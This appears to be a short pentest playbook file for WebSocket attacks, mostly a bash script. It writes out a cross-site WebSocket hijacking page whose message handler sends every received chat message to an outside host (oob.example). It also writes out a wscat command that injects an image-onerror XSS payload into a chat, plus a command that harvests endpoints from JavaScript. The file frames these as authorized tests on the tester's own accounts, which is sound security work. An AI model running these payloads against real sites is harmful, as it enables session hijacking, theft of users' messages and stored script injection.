# websocket-xss — Examples

WS endpoint found in JS: `wss://app.target.com/chat`.

```bash
D=target.com
# 1. find endpoints
rg -hoE 'wss?://[^"'\'' ]+' /tmp/js-$D 2>/dev/null | sort -u > outputs/vulns/$D/ws-endpoints.txt

# 2. CSWSH: local page on :8000 connecting cross-origin with victim (own) cookie
cat > /tmp/cswsh.html <<'EOF'
<script>
var ws = new WebSocket("wss://app.target.com/chat");
ws.onmessage = e => fetch("http://oob.example/?d="+encodeURIComponent(e.data));
</script>
EOF
python3 -m http.server 8000 -d /tmp &   # serve PoC; open in browser with your session

# 3. message injection: send as own user, check other client render
wscat -c "wss://app.$D/chat" -H "Cookie: session=you" <<'EOF'
{"action":"message","text":"<img src=x onerror=alert(document.domain)>"}
EOF
# then open the chat as your second account in headless chromium -> screenshot execution
```

Log to `websocket-leads.json` + `notes/session-<date>.md`.
